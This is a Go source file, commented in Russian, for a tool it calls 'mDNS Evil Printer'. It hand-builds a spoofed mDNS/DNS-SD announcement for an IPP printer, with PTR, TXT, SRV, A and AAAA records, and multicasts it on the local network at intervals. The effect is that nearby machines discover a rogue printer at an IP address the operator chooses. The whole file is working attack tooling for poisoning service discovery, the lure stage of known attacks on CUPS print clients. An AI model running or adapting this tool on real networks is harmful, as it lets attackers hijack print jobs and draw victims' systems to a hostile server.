package main

import (
	"bytes"
	"encoding/binary"
	"flag"
	"fmt"
	"log"
	"net"
	"os"
	"os/signal"
	"strings"
	"syscall"
	"time"
)

func encodeDNSName(name string) []byte {
	var buf bytes.Buffer
	parts := strings.Split(name, ".")
	for _, part := range parts {
		if len(part) == 0 {
			continue
		}
		buf.WriteByte(byte(len(part)))
		buf.WriteString(part)
	}
	buf.WriteByte(0)
	return buf.Bytes()
}

func encodeTXTRecord(txts []string) []byte {
	var buf bytes.Buffer
	for _, txt := range txts {
		buf.WriteByte(byte(len(txt)))
		buf.WriteString(txt)
	}
	return buf.Bytes()
}

func main() {
	// Парсим аргументы
	ip := flag.String("ip", "", "IP address to advertise (required)")
	name := flag.String("name", "Evil IPP Printer", "Service instance name")
	hostname := flag.String("host", "", "Hostname (default: <name>.local)")
	port := flag.Int("port", 631, "Port number")
	interval := flag.Int("interval", 5, "Announcement interval in seconds")
	duration := flag.Int("time", 0, "Run time in seconds (0 = forever)")
	flag.Parse()

	// Валидация IP
	if *ip == "" {
		fmt.Println("Error: IP address is required")
		fmt.Println("Usage: fakeMdns.exe -ip 127.0.0.1 [-name \"Evil IPP Printer\"] [-port 631]")
		fmt.Println("       [-interval 5] [-time 0] [-host evilprinter.local]")
		os.Exit(1)
	}

	advertisedIP := net.ParseIP(*ip)
	if advertisedIP == nil {
		log.Fatalf("Invalid IP address: %s", *ip)
	}

	// Определяем hostname
	if *hostname == "" {
		*hostname = strings.ToLower(strings.ReplaceAll(*name, " ", "")) + ".local"
	}

	fmt.Println("========================================")
	fmt.Println("mDNS Evil Printer - FINAL VERSION")
	fmt.Println("========================================")
	fmt.Printf("IP to advertise: %s\n", advertisedIP)
	fmt.Printf("Instance name: %s\n", *name)
	fmt.Printf("Hostname: %s\n", *hostname)
	fmt.Printf("Port: %d\n", *port)
	if *duration > 0 {
		fmt.Printf("Run time: %d seconds\n", *duration)
	} else {
		fmt.Println("Run time: Until interrupted")
	}
	fmt.Printf("Announcement interval: %d seconds\n", *interval)
	fmt.Println("========================================")

	// Создаем пакет один раз
	fullServiceName := *name + "._ipp._tcp.local"
	
	// TXT записи как в avahi
	txtRecords := []string{
		"txtvers=1",
		"qtotal=1",
		"rp=printers/" + strings.ReplaceAll(*name, " ", "_"),
		"ty=" + *name,
		"adminurl=http://" + *hostname + ":631/printers/" + strings.ReplaceAll(*name, " ", "_"),
		"priority=0",
		"product=(GPL Ghostscript)",
		"pdl=application/octet-stream,application/pdf,application/postscript,image/jpeg,image/png,image/urf",
		"URF=DM3",
	}

	var buf bytes.Buffer
	
	// DNS Header
	binary.Write(&buf, binary.BigEndian, uint16(0x0000)) // ID
	binary.Write(&buf, binary.BigEndian, uint16(0x8400)) // Flags: Response + Authoritative
	binary.Write(&buf, binary.BigEndian, uint16(0))      // Questions: 0
	binary.Write(&buf, binary.BigEndian, uint16(5))      // Answer RRs: 5
	binary.Write(&buf, binary.BigEndian, uint16(0))      // Authority RRs: 0
	binary.Write(&buf, binary.BigEndian, uint16(0))      // Additional RRs: 0
	
	// 1. PTR record
	buf.Write(encodeDNSName("_ipp._tcp.local"))
	binary.Write(&buf, binary.BigEndian, uint16(12))     // TYPE: PTR
	binary.Write(&buf, binary.BigEndian, uint16(1))      // CLASS: IN
	binary.Write(&buf, binary.BigEndian, uint32(4500))   // TTL
	
	ptrData := encodeDNSName(fullServiceName)
	binary.Write(&buf, binary.BigEndian, uint16(len(ptrData)))
	buf.Write(ptrData)
	
	// 2. TXT record
	txtData := encodeTXTRecord(txtRecords)
	
	buf.Write(encodeDNSName(fullServiceName))
	binary.Write(&buf, binary.BigEndian, uint16(16))     // TYPE: TXT
	binary.Write(&buf, binary.BigEndian, uint16(0x8001)) // CLASS: IN + Cache Flush
	binary.Write(&buf, binary.BigEndian, uint32(4500))   // TTL
	binary.Write(&buf, binary.BigEndian, uint16(len(txtData)))
	buf.Write(txtData)
	
	// 3. SRV record
	var srvBuf bytes.Buffer
	binary.Write(&srvBuf, binary.BigEndian, uint16(0))       // Priority
	binary.Write(&srvBuf, binary.BigEndian, uint16(0))       // Weight
	binary.Write(&srvBuf, binary.BigEndian, uint16(*port))   // Port
	srvBuf.Write(encodeDNSName(*hostname))                  // Target
	
	buf.Write(encodeDNSName(fullServiceName))
	binary.Write(&buf, binary.BigEndian, uint16(33))     // TYPE: SRV
	binary.Write(&buf, binary.BigEndian, uint16(0x8001)) // CLASS: IN + Cache Flush
	binary.Write(&buf, binary.BigEndian, uint32(120))    // TTL
	binary.Write(&buf, binary.BigEndian, uint16(srvBuf.Len()))
	buf.Write(srvBuf.Bytes())
	
	// 4. AAAA record (IPv6) - IPv4-mapped IPv6
	ipv4 := advertisedIP.To4()
	ipv6 := net.IP{0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0xff, 0xff, ipv4[0], ipv4[1], ipv4[2], ipv4[3]}
	
	buf.Write(encodeDNSName(*hostname))
	binary.Write(&buf, binary.BigEndian, uint16(28))     // TYPE: AAAA
	binary.Write(&buf, binary.BigEndian, uint16(0x8001)) // CLASS: IN + Cache Flush
	binary.Write(&buf, binary.BigEndian, uint32(120))    // TTL
	binary.Write(&buf, binary.BigEndian, uint16(16))     // RDLENGTH = 16
	buf.Write(ipv6)
	
	// 5. A record
	buf.Write(encodeDNSName(*hostname))
	binary.Write(&buf, binary.BigEndian, uint16(1))      // TYPE: A
	binary.Write(&buf, binary.BigEndian, uint16(0x8001)) // CLASS: IN + Cache Flush
	binary.Write(&buf, binary.BigEndian, uint32(120))    // TTL
	binary.Write(&buf, binary.BigEndian, uint16(4))      // RDLENGTH = 4
	buf.Write(ipv4)
	
	packet := buf.Bytes()
	
	fmt.Printf("Packet size: %d bytes\n", len(packet))
	fmt.Printf("A record: %s -> %s\n", *hostname, advertisedIP)
	fmt.Printf("AAAA record: %s -> %s\n", *hostname, ipv6)
	
	// Сохраняем пакет для анализа
	err := os.WriteFile("last_packet.bin", packet, 0644)
	if err == nil {
		fmt.Println("Packet saved to last_packet.bin for analysis")
	}
	
	// Настройка сети
	conn, err := net.DialUDP("udp4", nil, &net.UDPAddr{
		IP:   net.IPv4(224, 0, 0, 251),
		Port: 5353,
	})
	if err != nil {
		log.Fatal("Cannot create UDP socket:", err)
	}
	defer conn.Close()
	
	fmt.Println("\nStarting mDNS advertisement...")
	
	// Обработка Ctrl+C
	sig := make(chan os.Signal, 1)
	signal.Notify(sig, os.Interrupt, syscall.SIGTERM)
	
	// Таймер для анонсов
	ticker := time.NewTicker(time.Duration(*interval) * time.Second)
	defer ticker.Stop()
	
	// Логика работы по времени
	if *duration > 0 {
		fmt.Printf("Will run for %d seconds...\n", *duration)
		endTime := time.Now().Add(time.Duration(*duration) * time.Second)
		
		count := 0
		for time.Now().Before(endTime) {
			select {
			case <-ticker.C:
				count++
				_, err := conn.Write(packet)
				if err != nil {
					fmt.Printf("[ERROR] Send failed: %v\n", err)
				} else {
					fmt.Printf("[%s] Announcement #%d sent\n", 
						time.Now().Format("15:04:05"), count)
				}
			case <-sig:
				fmt.Println("\nInterrupted by user")
				return
			}
		}
		fmt.Println("\nTime limit reached, shutting down...")
	} else {
		fmt.Println("Press Ctrl+C to stop")
		
		count := 0
		for {
			select {
			case <-ticker.C:
				count++
				_, err := conn.Write(packet)
				if err != nil {
					fmt.Printf("[ERROR] Send failed: %v\n", err)
				} else {
					fmt.Printf("[%s] Announcement #%d sent\n", 
						time.Now().Format("15:04:05"), count)
				}
			case <-sig:
				fmt.Println("\nShutting down...")
				return
			}
		}
	}
}
